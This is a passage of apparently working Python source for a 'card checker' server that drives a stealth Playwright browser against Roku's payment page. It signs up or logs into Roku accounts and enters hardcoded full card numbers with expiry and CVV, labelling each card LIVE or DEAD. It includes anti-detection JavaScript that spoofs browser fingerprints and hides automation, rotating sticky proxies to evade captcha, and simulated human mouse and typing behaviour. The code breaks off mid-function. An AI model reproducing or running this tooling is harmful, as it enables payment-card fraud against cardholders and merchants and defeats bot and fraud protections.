# server.py — v9.1
#  · MODO DUAL controlado por MODE: 'checker' (default) o 'creator'
#  · MODE=creator → crea cuenta efímera + chequea tarjetas + DESCARTA (no persiste)
#  · MODE=checker → login + procesar tarjetas (flow v8.0, estable)
#  · Creator: proxy sticky (misma IP signup+check) → evade captcha
#  · Retry automático con cuentas frescas si una falla (max_accounts)
#  · Captcha manual si aparece (CAPTCHA_WAIT segundos)
#  · Nunca guarda cuenta efímera en account_store
import os
import re
import time
import base64
import logging
import random
import threading
import queue
import uuid
import secrets
import subprocess
from datetime import datetime
from flask import Flask, request, jsonify, send_file
from flask_cors import CORS
from playwright.sync_api import sync_playwright, TimeoutError as PlaywrightTimeout

import account_store
from mailtm_email import MailTMEmail

# ========== CONFIGURACIÓN ==========
MODE = os.environ.get('MODE', 'checker').lower().strip()
if MODE not in ('checker', 'creator'):
    MODE = 'checker'

HEADLESS = os.environ.get('HEADLESS', 'false').lower() == 'true'
SLOW_MO = int(os.environ.get('SLOW_MO', '150'))
ROKU_HOME_URL = 'https://my.roku.com/'
ROKU_ACCOUNT_URL = 'https://my.roku.com/account'
ROKU_PAYMENT_URL = 'https://my.roku.com/payment/account'
ROKU_SIGNUP_URL = os.environ.get(
    'ROKU_SIGNUP_URL',
    'https://my.roku.com/signup?next=https%3A%2F%2Fwww.roku.com%2F'
)

SYNC_TOKEN = os.environ.get('SYNC_TOKEN', '')
DEBUG_BROWSE_TOKEN = os.environ.get('DEBUG_BROWSE_TOKEN', '') or SYNC_TOKEN

OTP_WAIT = int(os.environ.get('OTP_WAIT', '120'))
MAX_RETRIES_PER_CARD = int(os.environ.get('MAX_RETRIES_PER_CARD', '2'))
MAX_ACCOUNT_RETRIES = int(os.environ.get('MAX_ACCOUNT_RETRIES', '3'))
POST_OTP_REDIRECT_WAIT = int(os.environ.get('POST_OTP_REDIRECT_WAIT', '30'))
POST_LOGIN_SETTLE = int(os.environ.get('POST_LOGIN_SETTLE', '3'))
MAX_CONSECUTIVE_TEMP_ERRORS = int(os.environ.get('MAX_CONSECUTIVE_TEMP_ERRORS', '3'))

# Creator (efímero)
CAPTCHA_WAIT = int(os.environ.get('CAPTCHA_WAIT', '180'))
MAX_SIGNUP_RETRIES = int(os.environ.get('MAX_SIGNUP_RETRIES', '3'))
DEFAULT_MAX_ACCOUNTS = int(os.environ.get('DEFAULT_MAX_ACCOUNTS', '1'))

# Datos fijos del signup
FIXED_NAME = os.environ.get('FIXED_NAME', 'aa')
FIXED_LASTNAME = os.environ.get('FIXED_LASTNAME', 'aa')
FIXED_PASSWORD = os.environ.get('FIXED_PASSWORD', 'aaaaaaaa')
FIXED_BIRTH_MONTH = os.environ.get('FIXED_BIRTH_MONTH', '1')
FIXED_BIRTH_DAY = os.environ.get('FIXED_BIRTH_DAY', '15')
FIXED_BIRTH_YEAR = os.environ.get('FIXED_BIRTH_YEAR', '1990')
FIXED_GENDER_VALUES = ['Male', 'M', 'm', 'male', 'Masculino', '1']

DEBUG_SCREENSHOTS_DIR = os.environ.get('DEBUG_SCREENSHOTS_DIR', './debug_screenshots')
ENABLE_DEBUG_SCREENSHOTS = os.environ.get('ENABLE_DEBUG_SCREENSHOTS', 'true').lower() == 'true'

# Proxy
PROXY_ENABLED = os.environ.get('PROXY_ENABLED', 'false').lower() == 'true'
PROXY_HOST = os.environ.get('PROXY_HOST', '')
PROXY_PORT = os.environ.get('PROXY_PORT', '')
PROXY_USER = os.environ.get('PROXY_USER', '')
PROXY_PASS = os.environ.get('PROXY_PASS', '')
PROXY_ROTATE_SESSION = os.environ.get('PROXY_ROTATE_SESSION', 'true').lower() == 'true'
PROXY_SESSION_LIFE_MIN = int(os.environ.get('PROXY_SESSION_LIFE_MIN', '30'))


def _build_proxy_config(sticky_session_id=None):
    if not PROXY_ENABLED or not PROXY_HOST or not PROXY_PORT:
        return None
    username = PROXY_USER
    if PROXY_ROTATE_SESSION and username:
        if '_session-' not in username:
            sid = sticky_session_id or secrets.token_hex(6)
            username = f"{username}_session-{sid}"
            if PROXY_SESSION_LIFE_MIN > 0 and '_life-' not in username:
                username = f"{username}_life-{PROXY_SESSION_LIFE_MIN}"
    return {
        'server': f'http://{PROXY_HOST}:{PROXY_PORT}',
        'username': username,
        'password': PROXY_PASS,
    }


BILLING_ADDRESS = "Av. Reforma 123"
BILLING_CITY = "Ciudad de México"
BILLING_REGION = "CDMX"
BILLING_POSTAL = "06000"
FIXED_CVV = "0000"

CARD_INPUTS = [
    "5256784430016294|03|2030|538",
    "5256784430057793|03|2030|712",
    "5256784430073196|03|2030|465",
    "5256784430030097|03|2030|245",
    "5256784430038298|03|2030|445",
    "5256784430072495|03|2030|539",
    "5256784430021690|03|2030|237",
    "5256784430017490|03|2030|678",
    "5256784430038991|03|2030|952",
    "5256784430012590|03|2030|261",
    "5256784430089390|03|2030|425",
    "5256784430096494|03|2030|953",
    "5256784430097591|03|2030|348",
    "5256784430019595|03|2030|237",
    "5256784430003995|03|2030|258",
]

logging.basicConfig(level=logging.INFO, format='%(asctime)s - %(levelname)s - %(message)s')
logger = logging.getLogger(__name__)

app = Flask(__name__)
CORS(app)

_check_lock = threading.Lock()


def _url_is_auth(url):
    u = (url or "").lower()
    return any(x in u for x in ('/signin', '/login', '/auth', 'sessiontimeout'))


def _force_all_ready_on_boot():
    try:
        all_accs = account_store.list_accounts()
        forced = 0
        for acc in all_accs:
            email = acc.get('email')
            if email and acc.get('status') != 'ready':
                if account_store.force_ready(email):
                    forced += 1
        return forced
    except Exception as e:
        logger.error(f"❌ _force_all_ready_on_boot: {e}")
        return 0


# ═══════════════════════════════════════════════════════════════════
# WORKER DEDICADO
# ═══════════════════════════════════════════════════════════════════
_worker_queue = queue.Queue()
_worker_results = {}
_worker_results_lock = threading.Lock()
_worker_thread = None
_worker_started_lock = threading.Lock()

_worker_state = {
    'checker': None, 'playwright': None, 'browser': None,
    'context': None, 'page': None,
    'account_email': None, 'account_password': None,
    'email_id': None, 'mailtm_password': None,
    'created_at': None, 'last_used_at': None,
}


def _ensure_worker():
    global _worker_thread
    with _worker_started_lock:
        if _worker_thread is not None and _worker_thread.is_alive():
            return
        _worker_thread = threading.Thread(target=_worker_loop, daemon=True, name="playwright-worker")
        _worker_thread.start()
        logger.info("🧵 Worker Playwright iniciado")


def _worker_loop():
    while True:
        try:
            job = _worker_queue.get()
        except Exception:
            continue
        if job is None:
            break
        job_id, func, args, kwargs = job
        try:
            result = func(*args, **kwargs)
            with _worker_results_lock:
                _worker_results[job_id] = ('ok', result)
        except Exception as e:
            logger.error(f"❌ Worker job error: {e}")
            with _worker_results_lock:
                _worker_results[job_id] = ('error', e)


def _submit_to_worker(func, *args, timeout=900, **kwargs):
    _ensure_worker()
    job_id = str(uuid.uuid4())
    _worker_queue.put((job_id, func, args, kwargs))
    start = time.time()
    while time.time() - start < timeout:
        with _worker_results_lock:
            res = _worker_results.get(job_id)
        if res is not None:
            with _worker_results_lock:
                _worker_results.pop(job_id, None)
            status, result = res
            if status == 'error':
                raise result
            return result
        time.sleep(0.05)
    with _worker_results_lock:
        _worker_results.pop(job_id, None)
    raise TimeoutError(f"Worker timeout after {timeout}s")


def _kill_orphan_chromium(reason=""):
    try:
        r = subprocess.run(
            ['pkill', '-9', '-f', 'chrom.*--disable-blink-features=AutomationControlled'],
            timeout=5, capture_output=True
        )
        if r.returncode == 0:
            logger.warning(f"🔪 Chromium huérfano killed ({reason or 'manual'})")
        return True
    except Exception as e:
        logger.debug(f"pkill failed: {e}")
        return False


# ═══════════════════════════════════════════════════════════════════
# BASE COMÚN — human behavior / stealth / browser
# ═══════════════════════════════════════════════════════════════════
class RokuBase:
    def __init__(self, headless=True):
        self.headless = headless
        if ENABLE_DEBUG_SCREENSHOTS:
            try:
                os.makedirs(DEBUG_SCREENSHOTS_DIR, exist_ok=True)
            except Exception:
                pass

    def _debug_shot(self, page, event, extra=""):
        try:
            url = ""
            try:
                url = page.url or ""
            except Exception:
                pass
            logger.info(f"📸 [{event}] url={url[:100]} {extra}")
            if not ENABLE_DEBUG_SCREENSHOTS:
                return
            ts = datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]
            safe = re.sub(r'[^a-zA-Z0-9_-]+', '_', event)[:50]
            path = os.path.join(DEBUG_SCREENSHOTS_DIR, f"{ts}_{safe}.png")
            ss = page.screenshot(full_page=True, timeout=5000)
            with open(path, 'wb') as f:
                f.write(ss)
        except Exception as e:
            logger.debug(f"debug_shot failed: {e}")

    def _stealth_js(self):
        return """
            Object.defineProperty(navigator, 'webdriver', { get: () => undefined });
            Object.defineProperty(navigator, 'languages', { get: () => ['es-MX', 'es', 'en-US', 'en'] });
            Object.defineProperty(navigator, 'plugins', {
                get: () => [
                    { name: 'PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' },
                    { name: 'Chrome PDF Viewer', filename: 'internal-pdf-viewer', description: 'Portable Document Format' }
                ]
            });
            if (!window.chrome) { window.chrome = { runtime: {}, loadTimes: function() {}, csi: function() {}, app: {} }; }
            Object.defineProperty(navigator, 'hardwareConcurrency', { get: () => 8 });
            Object.defineProperty(navigator, 'deviceMemory', { get: () => 8 });
            Object.defineProperty(navigator, 'platform', { get: () => 'Win32' });
            Object.defineProperty(navigator, 'vendor', { get: () => 'Google Inc.' });
            const getParameter = WebGLRenderingContext.prototype.getParameter;
            WebGLRenderingContext.prototype.getParameter = function(parameter) {
                if (parameter === 37445) return 'Intel Inc.';
                if (parameter === 37446) return 'Intel Iris OpenGL Engine';
                return getParameter.call(this, parameter);
            };
            const originalToDataURL = HTMLCanvasElement.prototype.toDataURL;
            HTMLCanvasElement.prototype.toDataURL = function() {
                const ctx = this.getContext('2d');
                if (ctx) {
                    try {
                        const imageData = ctx.getImageData(0, 0, this.width, this.height);
                        for (let i = 0; i < imageData.data.length; i += 1000) imageData.data[i] = imageData.data[i] ^ 1;
                        ctx.putImageData(imageData, 0, 0);
                    } catch (e) {}
                }
                return originalToDataURL.apply(this, arguments);
            };
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Array;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Promise;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Symbol;
            delete window.cdc_adoQpoasnfa76pfcZLmcfl_Window;
        """

    def _random_user_agent(self):
        return random.choice([
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/123.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/122.0.0.0 Safari/537.36",
            "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
        ])

    def _random_viewport(self):
        return random.choice([
            {'width': 1366, 'height': 768},
            {'width': 1920, 'height': 1080},
            {'width': 1536, 'height': 864},
            {'width': 1440, 'height': 900},
        ])

    def _launch_browser(self, playwright):
        logger.info(f"🌐 Lanzando Chromium (headless={self.headless}, slow_mo={SLOW_MO})...")
        browser = playwright.chromium.launch(
            headless=self.headless,
            slow_mo=SLOW_MO,
            args=[
                '--no-sandbox', '--disable-setuid-sandbox',
                '--disable-blink-features=AutomationControlled',
                '--disable-features=IsolateOrigins,site-per-process',
                '--disable-dev-shm-usage',
                '--no-first-run', '--no-default-browser-check', '--disable-infobars',
                '--window-size=1366,768',
            ]
        )
        logger.info("🌐 Chromium lanzado ✅")
        return browser

    def _new_context(self, browser, proxy_config=None, sticky=False):
        context_kwargs = dict(
            user_agent=self._random_user_agent(),
            viewport=self._random_viewport(),
            locale='es-MX',
            timezone_id='America/Mexico_City',
            extra_http_headers={
                'Accept-Language': 'es-MX,es;q=0.9,en-US;q=0.8,en;q=0.7',
                'DNT': '1',
            },
            ignore_https_errors=True,
        )
        if proxy_config:
            context_kwargs['proxy'] = proxy_config
            logger.info(
                f"🔌 Proxy {'STICKY' if sticky else 'activo'} → {proxy_config['server']} | "
                f"user={proxy_config['username'][:80]}"
            )
        else:
            logger.info("🔌 Proxy DESHABILITADO")
        context = browser.new_context(**context_kwargs)
        try:
            context.clear_cookies()
            context.clear_permissions()
        except Exception:
            pass
        context.add_init_script(self._stealth_js())
        return context

    def _cleanup(self, page, context, browser, playwright):
        for obj, name in ((page, "page"), (context, "context"),
                          (browser, "browser"), (playwright, "playwright")):
            try:
                if obj:
                    obj.close() if name != "playwright" else obj.stop()
            except Exception:
                pass

    def _human_delay(self, min_s=0.3, max_s=0.8):
        time.sleep(random.uniform(min_s, max_s))

    def _bezier_move(self, page, start, end, steps=25):
        try:
            sx, sy = start
            ex, ey = end
            cx = sx + (ex - sx) * 0.5 + random.randint(-100, 100)
            cy = sy + (ey - sy) * 0.5 + random.randint(-100, 100)
            for i in range(1, steps + 1):
                t = i / steps
                x = (1 - t) ** 2 * sx + 2 * (1 - t) * t * cx + t ** 2 * ex
                y = (1 - t) ** 2 * sy + 2 * (1 - t) * t * cy + t ** 2 * ey
                page.mouse.move(x, y)
                time.sleep(random.uniform(0.005, 0.02))
        except Exception:
            pass

    def _human_move_to(self, page, x, y):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            self._bezier_move(
                page,
                (random.randint(100, vp['width'] - 100), random.randint(100, vp['height'] - 100)),
                (x, y),
            )
        except Exception:
            try:
                page.mouse.move(x, y)
            except Exception:
                pass

    def _warmup(self, page, seconds=5):
        logger.info(f"🔥 Warm-up: {seconds}s...")
        start = time.time()
        vp = page.viewport_size or {'width': 1366, 'height': 768}
        while time.time() - start < seconds:
            try:
                self._human_move_to(
                    page,
                    random.randint(150, vp['width'] - 150),
                    random.randint(150, vp['height'] - 150),
                )
                self._human_delay(0.4, 1.0)
                if random.random() < 0.4:
                    page.mouse.wheel(0, random.randint(80, 400))
                    self._human_delay(0.3, 0.8)
            except Exception:
                break

    def _human_settle(self, page, seconds=2):
        try:
            start = time.time()
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            while time.time() - start < seconds:
                self._human_move_to(
                    page,
                    random.randint(150, vp['width'] - 150),
                    random.randint(150, vp['height'] - 150),
                )
                self._human_delay(0.3, 0.7)
        except Exception:
            pass

    def _jiggle(self, page):
        try:
            vp = page.viewport_size or {'width': 1366, 'height': 768}
            self._human_move_to(
                page,
                random.randint(100, vp['width'] - 100),
                random.randint(100, vp['height'] - 100),
            )
            self._human_delay(0.3, 0.8)
        except Exception:
            pass

    def _human_type(self, page, locator, value, field_name):
        try:
            locator.scroll_into_view_if_needed(timeout=3000)
            box = locator.bounding_box()
            if box:
                self._human_move_to(
                    page,
                    box['x'] + box['width'] * 0.5,
                    box['y'] + box['height'] * 0.5,
                )
                self._human_delay(0.2, 0.5)
            locator.click()
            self._human_delay(0.3, 0.7)
            try:
                locator.fill("")
            except Exception:
                pass
            self._human_delay(0.2, 0.4)
            for char in value:
                locator.type(char, delay=0)
                if random.random() < 0.15:
                    time.sleep(random.uniform(0.15, 0.4))
                else:
                    time.sleep(random.uniform(0.05, 0.15))
            self._human_delay(0.3, 0.6)
            if locator.input_value() == value:
                logger.info(f"   ✅ {field_name} = '{value}'")
                return True
            return False
        except Exception as e:
            logger.debug(f"human_type {field_name}: {e}")
            return False

    def _try_fill(self, page, candidates, value, field_name):
        for sel in candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0:
                    continue
                if not loc.is_visible() or not loc.is_editable():
                    continue
                if self._human_type(page, loc, value, field_name):
                    return True
            except Exception:
                pass
        logger.error(f"   ❌ NO se pudo rellenar {field_name}")
        return False

    def _select_option_safe(self, select_loc, preferred_values, preferred_labels, field_name):
        if select_loc.count() == 0:
            return False
        try:
            options = select_loc.evaluate(
                "el => Array.from(el.options).map(o => ({v: o.value, t: o.text}))"
            )
        except Exception:
            options = []
        for v in preferred_values:
            try:
                select_loc.select_option(value=v, timeout=2000)
                logger.info(f"   ✅ {field_name} = '{v}'")
                self._human_delay(0.2, 0.5)
                return True
            except Exception:
                pass
        for lbl in preferred_labels:
            try:
                select_loc.select_option(label=lbl, timeout=2000)
                logger.info(f"   ✅ {field_name} = '{lbl}'")
                self._human_delay(0.2, 0.5)
                return True
            except Exception:
                pass
        for i, opt in enumerate(options):
            v = opt.get('v', '')
            if v and v not in ('', 'default', '-1'):
                try:
                    select_loc.select_option(index=i, timeout=2000)
                    self._human_delay(0.2, 0.5)
                    return True
                except Exception:
                    continue
        return False


# ═══════════════════════════════════════════════════════════════════
# CHECKER — login + payment
# ═══════════════════════════════════════════════════════════════════
class RokuPaymentChecker(RokuBase):
    PAYMENT_PAUSE = 2.5

    def __init__(self, headless=True):
        super().__init__(headless)
        self._last_result_screenshot = None
        self._last_result_reason = None
        self._last_result_card = None
        self._consecutive_temp_errors = 0

    def _capture_result_state(self, page, card_last4, reason):
        for attempt in range(3):
            try:
                ss = page.screenshot(full_page=True, timeout=5000)
                self._last_result_screenshot = base64.b64encode(ss).decode()
                self._last_result_reason = reason
                self._last_result_card = card_last4
                if ENABLE_DEBUG_SCREENSHOTS:
                    try:
                        ts = datetime.now().strftime('%Y%m%d_%H%M%S_%f')[:-3]
                        path = os.path.join(DEBUG_SCREENSHOTS_DIR, f"{ts}_result_{reason}_{card_last4}.png")
                        with open(path, 'wb') as f:
                            f.write(ss)
                    except Exception:
                        pass
                return
            except Exception as e:
                if attempt < 2 and 'closed' in str(e).lower():
                    time.sleep(0.4)
                else:
                    logger.warning(f"⚠️ No se pudo capturar screenshot: {e}")
                    return

    def _ensure_screenshot(self, page, reason="no_result"):
        if self._last_result_screenshot:
            return
        try:
            self._capture_result_state(page, "0000", reason)
        except Exception:
            pass

    def _fill_mui_input(self, page, selector_candidates, value, field_name):
        value_digits = re.sub(r'\D', '', value)
        is_numeric = len(value_digits) >= 6
        for sel in selector_candidates:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                box = loc.bounding_box()
                if box:
                    self._human_move_to(
                        page,
                        box['x'] + box['width'] * 0.5,
                        box['y'] + box['height'] * 0.5,
                    )
                    self._human_delay(0.2, 0.5)
                loc.click()
                self._human_delay(0.2, 0.4)
                loc.fill("", timeout=3000)
                self._human_delay(0.1, 0.3)
                for char in value:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.04, 0.12))
                self._human_delay(0.4, 0.8)
                current = loc.input_value()
                current_digits = re.sub(r'\D', '', current)
                match = (current_digits == value_digits) if is_numeric else (current == value)
                if match:
                    logger.info(f"      ✅ {field_name} = '{current}'")
                    return True
            except Exception:
                pass
        return False

    def _replace_card_number(self, page, card_number):
        expected_digits = re.sub(r'\D', '', card_number)
        for sel in ['input#roku-pay-card-form-number',
                    'input[data-cy="roku-pay-card-form-number-input"]',
                    'input[name="cc_number"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                box = loc.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                    self._human_delay(0.2, 0.4)
                loc.dblclick()
                self._human_delay(0.3, 0.6)
                page.keyboard.press("Backspace")
                self._human_delay(0.2, 0.4)
                if loc.input_value():
                    loc.fill("")
                    self._human_delay(0.1, 0.3)
                for char in card_number:
                    loc.type(char, delay=0)
                    time.sleep(random.uniform(0.05, 0.15))
                self._human_delay(0.4, 0.8)
                if re.sub(r'\D', '', loc.input_value()) == expected_digits:
                    logger.info(f"      ✅ Número reemplazado = '{loc.input_value()}'")
                    return True
            except Exception:
                pass
        return False

    def _fill_card_number_smart(self, page, card_number):
        for sel in ['input#roku-pay-card-form-number',
                    'input[data-cy="roku-pay-card-form-number-input"]',
                    'input[name="cc_number"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() == 0 or not loc.is_visible():
                    continue
                current = loc.input_value() or ""
                if len(re.sub(r'\D', '', current)) >= 13:
                    return self._replace_card_number(page, card_number)
                return self._fill_mui_input(page, [sel], card_number, "Número tarjeta")
            except Exception:
                continue
        return False

    def _ensure_address_filled(self, page):
        fields = [
            (['input#roku-pay-billing-address-line1'], BILLING_ADDRESS, "Dirección"),
            (['input#roku-pay-billing-address-city'], BILLING_CITY, "Ciudad"),
            (['input#roku-pay-billing-address-state'], BILLING_REGION, "Región"),
            (['input#roku-pay-billing-address-postalCode'], BILLING_POSTAL, "Código Postal"),
        ]
        for selectors, value, name in fields:
            filled = False
            for sel in selectors:
                try:
                    loc = page.locator(sel).first
                    if loc.count() > 0 and loc.is_visible() and loc.input_value().strip():
                        filled = True
                        break
                except Exception:
                    pass
            if not filled:
                self._fill_mui_input(page, selectors, value, name)
                self._human_delay(0.3, 0.7)

    def _close_modal_x(self, page):
        try:
            btn = page.locator('button:has(svg path[d*="M4.565 4.146"])').first
            if btn.count() > 0 and btn.is_visible():
                self._human_move_to(page, 0, 0)
                btn.click()
                self._human_delay(1.5, 2.5)
                return True
        except Exception:
            pass
        try:
            page.keyboard.press("Escape")
            self._human_delay(1.0, 2.0)
            return True
        except Exception:
            pass
        return False

    def _modal_is_open(self, page):
        for sel in ['input#roku-pay-card-form-number',
                    'input[data-cy="roku-pay-card-form-number-input"]',
                    'input[name="cc_number"]',
                    'input[autocomplete="cc-number"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible(timeout=200):
                    return True
            except Exception:
                pass
        return False

    def _open_card_panel_normal(self, page):
        try:
            option = page.locator('p:has-text("Tarjeta de crédito o débito")').first
            if option.count() > 0 and option.is_visible():
                box = option.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                    self._human_delay(0.3, 0.7)
                option.click()
                logger.info("   ✅ Panel abierto")
                self._human_delay(1.5, 2.5)
                return True
        except Exception:
            pass
        try:
            self._human_delay(0.5, 1.0)
            page.locator('text=Tarjeta de crédito').first.click(timeout=3000)
            logger.info("   ✅ Panel abierto (fallback)")
            self._human_delay(1.5, 2.5)
            return True
        except Exception:
            pass
        return False

    def _click_replace_payment_method(self, page):
        self._human_delay(1.0, 2.0)
        replace_clicked = False
        try:
            link = page.locator('[data-cy="roku-pay-mop-card-replace-link"]').first
            if link.count() > 0 and link.is_visible():
                box = link.bounding_box()
                if box:
                    self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                    self._human_delay(0.3, 0.6)
                link.click()
                replace_clicked = True
        except Exception:
            pass
        if not replace_clicked:
            try:
                link = page.get_by_text('Reemplazar el método de pago').first
                if link.count() > 0 and link.is_visible():
                    link.click()
                    replace_clicked = True
            except Exception:
                pass
        if not replace_clicked:
            return self._open_card_panel_normal(page)
        self._human_delay(1.5, 2.5)
        return self._open_card_panel_normal(page)

    def _page_is_auth(self, page):
        try:
            url = (page.url or "").lower()
            if _url_is_auth(url):
                return True
            for sel in ['input[type="password"]', 'input#password',
                        'button:has-text("Iniciar sesión")', 'button:has-text("Sign In")']:
                try:
                    if page.locator(sel).first.is_visible(timeout=200):
                        return True
                except Exception:
                    pass
            return False
        except Exception:
            return False

    def _page_is_logged_in(self, page):
        try:
            url = (page.url or "").lower()
            if _url_is_auth(url):
                return False
            for sel in ['button:has-text("Actualizar métodos de pago")',
                        '[data-cy="payment-title"]',
                        'p:has-text("Tarjeta de crédito o débito")',
                        'text=Reemplazar el método de pago',
                        'input#roku-pay-card-form-number']:
                try:
                    if page.locator(sel).first.is_visible(timeout=300):
                        return True
                except Exception:
                    pass
            return False
        except Exception:
            return False

    def _wait_for_login_state(self, page, timeout_s=6):
        start = time.time()
        while time.time() - start < timeout_s:
            try:
                url = (page.url or "").lower()
                if _url_is_auth(url):
                    return 'auth'
                if self._page_is_logged_in(page):
                    return 'logged_in'
                if 'payment/account' in url:
                    time.sleep(0.3)
                    continue
            except Exception:
                pass
            time.sleep(0.2)
        return 'unknown'

    def _visible_text(self, page, pattern):
        try:
            loc = page.get_by_text(re.compile(pattern, re.IGNORECASE))
            cnt = loc.count()
            if cnt == 0:
                return False
            for i in range(min(cnt, 3)):
                try:
                    if loc.nth(i).is_visible(timeout=30):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_success_signal(self, page, card_last4):
        for pat in [r'se guard[óo] tu m[ée]todo de pago',
                    r'm[ée]todo de pago guardado',
                    r'payment method (?:was )?saved']:
            if self._visible_text(page, pat):
                return True
        try:
            loc = page.locator(f"text=/[•●○▪▫◾◽*]{{2,}}\\s*{re.escape(card_last4)}/")
            for i in range(min(loc.count(), 3)):
                try:
                    if loc.nth(i).is_visible(timeout=30):
                        return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_decline_signal(self, page):
        for pat in [r'no se puede validar tu informaci[oó]n de pago',
                    r'comprueba los datos de tu tarjeta y vuelve a intentarlo',
                    r'no se puede validar.{0,150}comprueba los datos']:
            if self._visible_text(page, pat):
                return True
        return False

    def _has_temp_error_signal(self, page):
        if self._has_decline_signal(page):
            return False
        for pat in [r'se produjo un error\.?\s*vuelve a intentarlo',
                    r'se produjo un error', r'algo sali[oó] mal']:
            if self._visible_text(page, pat):
                return True
        try:
            alerts = page.locator('[role="alert"]')
            for i in range(min(alerts.count(), 3)):
                try:
                    if alerts.nth(i).is_visible(timeout=30):
                        txt = (alerts.nth(i).inner_text(timeout=100) or "").lower()
                        if 'se produjo un error' in txt or 'vuelve a intentarlo' in txt:
                            if 'no se puede validar' in txt:
                                return False
                            return True
                except Exception:
                    continue
        except Exception:
            pass
        return False

    def _has_error_signal_any(self, page):
        return self._has_decline_signal(page) or self._has_temp_error_signal(page)

    def _detect_payment_result(self, page, card_last4, timeout=20):
        logger.info(f"   ⏳ Esperando resultado para ****{card_last4}...")
        self._human_delay(2.0, 3.5)
        for _ in range(6):
            if not self._has_error_signal_any(page):
                break
            time.sleep(1)
        start = time.time()
        while time.time() - start < timeout:
            if self._has_success_signal(page, card_last4):
                logger.info("   ✅ Éxito → LIVE")
                self._capture_result_state(page, card_last4, 'live')
                return 'LIVE', 'success_visible'
            if self._has_decline_signal(page):
                logger.warning("   ❌ Decline → DEAD")
                self._capture_result_state(page, card_last4, 'dead')
                return 'DEAD', 'decline_long_message'
            if self._has_temp_error_signal(page):
                logger.warning("   ⚠️ Error temporal → ERROR_TEMP")
                self._capture_result_state(page, card_last4, 'error_temp')
                return 'ERROR_TEMP', 'temp_short_error'
            time.sleep(0.5)
        logger.warning(f"   ⚠️ Sin señal en {timeout}s → UNKNOWN")
        self._capture_result_state(page, card_last4, 'unknown')
        return 'UNKNOWN', 'no_signal_timeout'

    def _click_save_button(self, page):
        self._jiggle(page)
        self._human_delay(0.3, 0.8)
        for btn_sel in ['button[data-cy*="submit" i]',
                        'button[data-cy*="save" i]',
                        'button[type="submit"]']:
            try:
                btn = page.locator(btn_sel).first
                if btn.count() > 0 and btn.is_visible():
                    box = btn.bounding_box()
                    if box:
                        self._human_move_to(page, box['x'] + box['width'] / 2, box['y'] + box['height'] / 2)
                        self._human_delay(0.2, 0.5)
                    btn.click()
                    return True
            except Exception:
                continue
        for btn_text in ['Guardar', 'Continuar', 'Save', 'Agregar']:
            try:
                btn = page.get_by_role("button", name=re.compile(btn_text, re.IGNORECASE))
                if btn.count() > 0 and btn.first.is_visible():
                    btn.first.click()
                    return True
            except Exception:
                continue
        return False

    # ── LOGIN ─────────────────────────────────────────────────
    def _detect_otp_prompt(self, page):
        for kw in ['verification code', 'código de verificación', 'codigo de verificacion',
                   'enter the code', 'enter code', 'code we sent', 'código enviado',
                   'one-time', 'two-factor', '2-step', 'verifica tu identidad',
                   "verify it's you", 'ingresa el código',
                   'estás iniciando sesión', 'iniciando sesión', 'deseas iniciar sesión']:
            try:
                loc = page.get_by_text(re.compile(kw, re.IGNORECASE))
                if loc.count() > 0 and loc.first.is_visible(timeout=200):
                    return True
            except Exception:
                pass
        for sel in ['input[autocomplete="one-time-code"]',
                    'input[name*="code" i]', 'input[id*="code" i]',
                    'input[name="otp"]', 'input[id="otp"]',
                    'input[inputmode="numeric"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    return True
            except Exception:
                pass
        return False

    def _fill_otp(self, page, otp):
        for sel in ['input[autocomplete="one-time-code"]',
                    'input[name*="code" i]', 'input[id*="code" i]',
                    'input[name="otp"]', 'input[id="otp"]',
                    'input[inputmode="numeric"]']:
            try:
                loc = page.locator(sel).first
                if loc.count() > 0 and loc.is_visible():
                    loc.click()
                    self._human_delay(0.2, 0.4)
                    loc.fill(otp)
                    self._human_delay(0.3, 0.6)
                    logger.info("   ✅ OTP rellenado")
                    for txt in ['Verify', 'Verificar', 'Continue', 'Continuar',
                                'Submit', 'Enviar', 'Next', 'Siguiente']:
                        try:
                            btn = page.get_by_role("button", name=re.compile(txt, re.IGNORECASE))
                            if btn.count() > 0 and btn.first.is_visible():
                                btn.first.click()
                                logger.info(f"   ✅ Clic '{txt}' (OTP)")
                                return True
                        except Exception:
                            continue
                    try:
                        page.keyboard.press("Enter")
                        return True
                    except Exception:
                        pass
            except Exception:
                continue
        return False

    def _wait_login_outcome(self, page, email_client, timeout=150, initial_ignore_ids=None):
        start = time.time()
        otp_attempted = False
        otp_completed_at = None
        natural_redirect_started_at = None
        ignored_ids = set(initial_ignore_ids or [])
        otp_retry_count = 0
        MAX_OTP_RETRIES = 2
        last_log = 0

        logger.info(f"   ⏳ Esperando outcome login (max {timeout}s)...")

        while time.time() - start < timeout:
            elapsed = int(time.time() - start)
            if elapsed - last_log >= 10:
                try:
                    url_now = page.url
                except Exception:
                    url_now = "<dead>"
                logger.info(f"   ⏳ [{elapsed}s] url={url_now[:75]} otp_attempted={otp_attempted}")
                last_log = elapsed

            try:
                cur = page.url.lower()
